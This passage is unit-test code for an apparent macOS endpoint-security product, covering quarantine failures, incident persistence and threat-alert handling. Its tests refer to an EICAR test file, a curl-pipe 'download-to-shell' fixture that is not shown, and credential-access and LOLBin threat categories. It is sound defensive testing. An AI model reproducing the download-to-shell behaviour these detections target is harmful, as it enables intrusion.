            XCTAssertFalse(failure.statusLine.contains("NickExtensionXPC"))
            completed.fulfill()
        }

        await fulfillment(of: [completed], timeout: 1)
    }

    func test_unstructuredQuarantineReplyPreservesServiceMessage() {
        let failure = ExtensionXPCClient.unstructuredQuarantineFailure(
            message: "Nick re-scanned the file and could not confirm the detection. The file was not moved."
        )

        XCTAssertEqual(
            failure.statusLine,
            "Nick re-scanned the file and could not confirm the detection. The file was not moved."
        )
        XCTAssertNotEqual(failure.reason, .protectionDisconnected)
    }

    @MainActor
    func test_automaticEROFSUsesSharedWordingAndNotifiesOnce() throws {
        let failure = QuarantineFailure(
            reason: .readOnlyVolume,
            errorDomain: NSPOSIXErrorDomain,
            errorCode: Int(EROFS),
            volumeName: "NickReadOnly"
        )
        let report = RemediationReport(
            timestamp: Date(timeIntervalSince1970: 123),
            threatPath: "/Volumes/NickReadOnly/eicar.com",
            threatName: "EICAR Anti-Malware Test File",
            quarantineRecord: nil,
            actions: [RemediationAction(
                type: .quarantineFile,
                target: "/Volumes/NickReadOnly/eicar.com",
                success: false,
                detail: failure.statusLine,
                quarantineFailure: failure
            )]
        )
        let finding = ExtensionFinding(report: report)
        XCTAssertEqual(finding.signal.title, "EICAR Anti-Malware Test File")
        XCTAssertEqual(finding.signal.metadata["remediationStatusLine"], failure.statusLine)
        XCTAssertEqual(finding.recommendedAction, failure.guidance)

        let store = IncidentStore(persistOnInit: false)
        let alert = ThreatAlert(
            score: finding.score,
            content: AlertContent(
                title: finding.signal.title, description: finding.signal.description,
                severity: finding.signal.severity, recommendedAction: finding.recommendedAction
            ),
            contributingSignals: [finding.signal], timestamp: finding.signal.timestamp
        )
        let result = store.ingest([alert])
        XCTAssertEqual(result.newlyActionable.count, 1)
        XCTAssertEqual(store.incidents.first?.actions.last?.action, .quarantineFailed)
        XCTAssertEqual(store.ingest([alert]).newlyActionable.count, 0)
    }

    @MainActor
    func test_failedRootWriteRedeliveryUsesRealStoreAndAcksOnlyRetryGeneration() async throws {
        let client = ExtensionXPCClient()
        client.incidentStoreReadyProvider = { true }
        let store = IncidentStore(persistOnInit: false)
        let snapshot = try JSONEncoder().encode(IncidentStoreSnapshot(
            incidents: [], dismissalTombstones: [], expectedCooldowns: [:]
        ))
        try store.installPrivilegedSnapshot(snapshot) { _, _ in
            // This in-memory store test does not need an external persistence sink.
        }
        client.findingHandler = { finding in
            let alert = ThreatAlert(
                score: finding.score,
                content: AlertContent(
                    title: finding.signal.title, description: finding.signal.description,
                    severity: finding.signal.severity, recommendedAction: finding.recommendedAction
                ),
                contributingSignals: [finding.signal], timestamp: finding.signal.timestamp
            )
            return store.ingest([alert]).outcomes.first ?? .failed
        }
        var attempts = 0
        client.incidentPersistenceOverride = { generation in
            attempts += 1
            guard attempts > 1 else { return (generation, false) }
            store.confirmDurablePersistence(generation: generation)
            return (generation, true)
        }
        let event = IncidentStorePersistenceTests.tamperEvent(operation: .unlink)
        let persisted = PersistedExtensionFinding(kind: .threat, payload: try JSONEncoder().encode(event))

        let first = await client.receivePersisted(persisted)
        XCTAssertNil(first)
        XCTAssertEqual(client.ackWithoutPersistenceCount, 0)
        XCTAssertTrue(store.hasUnconfirmedChanges)

        let retry = await client.receivePersisted(persisted)
        XCTAssertEqual(retry, event.id)
        XCTAssertEqual(client.ackWithoutPersistenceCount, 0)
        XCTAssertFalse(store.hasUnconfirmedChanges)
        XCTAssertEqual(store.incidents.first?.alert.occurrenceCount, 1)
    }

    @MainActor
    func test_persistedLOLBinExecUsesRealIngestPathAndDurablyAcknowledgesOnce() async throws {
        let client = ExtensionXPCClient()
        client.incidentStoreReadyProvider = { true }
        let store = IncidentStore(persistOnInit: false)
        let snapshot = try JSONEncoder().encode(IncidentStoreSnapshot(
            incidents: [], dismissalTombstones: [], expectedCooldowns: [:]
        ))
        try store.installPrivilegedSnapshot(snapshot) { _, _ in
            // This in-memory store test does not need an external persistence sink.
        }
        client.findingHandler = { finding in
            let alert = ThreatAlert(
                id: finding.signal.id,
                score: finding.score,
                content: AlertContent(
                    title: finding.signal.title,
                    description: finding.signal.description,
                    severity: finding.signal.severity,
                    recommendedAction: finding.recommendedAction
                ),
                contributingSignals: [finding.signal],
                timestamp: finding.signal.timestamp
            )
            return store.ingest([alert]).outcomes.first ?? .failed
        }
        client.incidentPersistenceOverride = { generation in
            store.confirmDurablePersistence(generation: generation)
            return (generation, true)
        }
        let event = LOLBinTestFixtures.curlPipeEvent(pid: 421)
        let persisted = PersistedExtensionFinding(kind: .threat, payload: try JSONEncoder().encode(event))

        let firstDelivery = await client.receivePersisted(persisted)
        XCTAssertEqual(firstDelivery, event.id)
        let incident = try XCTUnwrap(store.incidents.first)
        XCTAssertTrue(incident.alert.hasProtectedEvidence)
        XCTAssertEqual(incident.alert.severity, .critical)
        XCTAssertEqual(
            UserFacingAlertBuilder.shared.build(from: incident.alert).headline,
            "Download-to-shell command detected"
        )
        let replayDelivery = await client.receivePersisted(persisted)
        XCTAssertEqual(replayDelivery, event.id)
        XCTAssertEqual(store.incidents.count, 1)
        XCTAssertEqual(store.incidents.first?.alert.occurrenceCount, 1)
        XCTAssertEqual(client.ackWithoutPersistenceCount, 0)
    }

    @MainActor
    func test_suppressedDismissalAcksAndCountsWithoutPersistenceWait() async throws {
        let client = ExtensionXPCClient()
        client.incidentStoreReadyProvider = { true }
        client.findingHandler = { _ in .suppressedByPolicy("dismissal") }
        client.incidentPersistenceOverride = { _ in XCTFail("suppression must not await a write"); return nil }
        let event = IncidentStorePersistenceTests.tamperEvent(operation: .unlink)
        let persisted = PersistedExtensionFinding(kind: .threat, payload: try JSONEncoder().encode(event))

        let result = await client.receivePersisted(persisted)
        XCTAssertEqual(result, event.id)
        XCTAssertEqual(client.suppressedByDismissalCount, 1)
        XCTAssertEqual(client.ackWithoutPersistenceCount, 0)
    }

    @MainActor
    func test_persistedOutcomeCannotAckFromDifferentGeneration() async throws {
        let client = ExtensionXPCClient()
        client.incidentStoreReadyProvider = { true }
        client.findingHandler = { _ in .coalesced(7) }
        client.incidentPersistenceOverride = { _ in (8, true) }
        let event = IncidentStorePersistenceTests.tamperEvent(operation: .openWrite)
        let persisted = PersistedExtensionFinding(kind: .threat, payload: try JSONEncoder().encode(event))

        let result = await client.receivePersisted(persisted)
        XCTAssertNil(result)
        XCTAssertTrue(client.failedThreatEventIDs.contains(event.id))
        XCTAssertEqual(client.ackWithoutPersistenceCount, 0)
    }

    @MainActor
    func testOrdinaryAllowedEventDoesNotScheduleSignatureInspection() async {
        let event = ESEvent(eventType: .authOpen, processPath: "/tmp/ordinary-reader", pid: 45,
            parentPid: 1, filePath: "/tmp/ordinary-document", decision: .allow)
        let finding = await ExtensionFinding.resolve(event: event) { _ in
            XCTFail("An event without denial or threat evidence must not inspect signatures")
            return .unknown
        }
        XCTAssertNil(finding)
    }

    @MainActor
    func testFindingSignatureResolutionRunsOffMainAndPreservesEvidence() async throws {
        let event = ESEvent(eventType: .authExec, processPath: "/usr/bin/parent", pid: 42,
            parentPid: 1, filePath: "/usr/bin/target", decision: .allow,
            threat: .init(threatName: "Synthetic command", threatFamily: "lolbin-behavior",
                metadata: ["execTargetPath": "/usr/bin/target", "detectionKind": "lolbin-behavior", "rule": "synthetic", "ruleTier": "review"]))
        let expected = ExtensionFinding(event: event, signingResolver: { _ in
            .signed(teamID: "APPLE_PLATFORM", signingID: "com.apple.target")
        })
        let resolved = await ExtensionFinding.resolve(event: event) { path in
            XCTAssertFalse(Thread.isMainThread)
            XCTAssertEqual(path, "/usr/bin/target")
            return .signed(teamID: "APPLE_PLATFORM", signingID: "com.apple.target")
        }
        let finding = try XCTUnwrap(resolved)
        XCTAssertEqual(finding.signal.id, expected?.signal.id)
        XCTAssertEqual(finding.signal.metadata, expected?.signal.metadata)
        XCTAssertEqual(finding.signal.processInfo?.signingStatus, expected?.signal.processInfo?.signingStatus)
        XCTAssertEqual(finding.score, expected?.score)
    }

    @MainActor
    func testSlowFindingResolverDoesNotBlockMainActor() async throws {
        let started = expectation(description: "resolver working")
        let unblock = DispatchSemaphore(value: 0)
        let event = ESEvent(eventType: .authOpen, processPath: "/tmp/synthetic-reader", pid: 44,
            parentPid: 1, filePath: "/tmp/synthetic", decision: .deny,
            threat: .init(threatName: "Synthetic denial", threatFamily: "credential-access", metadata: [:]))
        let task = Task {
            await ExtensionFinding.resolve(event: event) { _ in
                XCTAssertFalse(Thread.isMainThread)
                started.fulfill()
                _ = unblock.wait(timeout: .now() + 2)
                return .unknown
            }
        }
        await fulfillment(of: [started], timeout: 2)
        XCTAssertTrue(Thread.isMainThread)
        unblock.signal()
        let finding = await task.value
        XCTAssertNotNil(finding)
    }

}

private final class LockedDataRecorder: @unchecked Sendable {
    private let lock = NSLock()
    private var recorded: [Data] = []

    func append(_ data: Data) {
        lock.withLock { recorded.append(data) }
    }

    func values() -> [Data] {
        lock.withLock { recorded }
    }

}
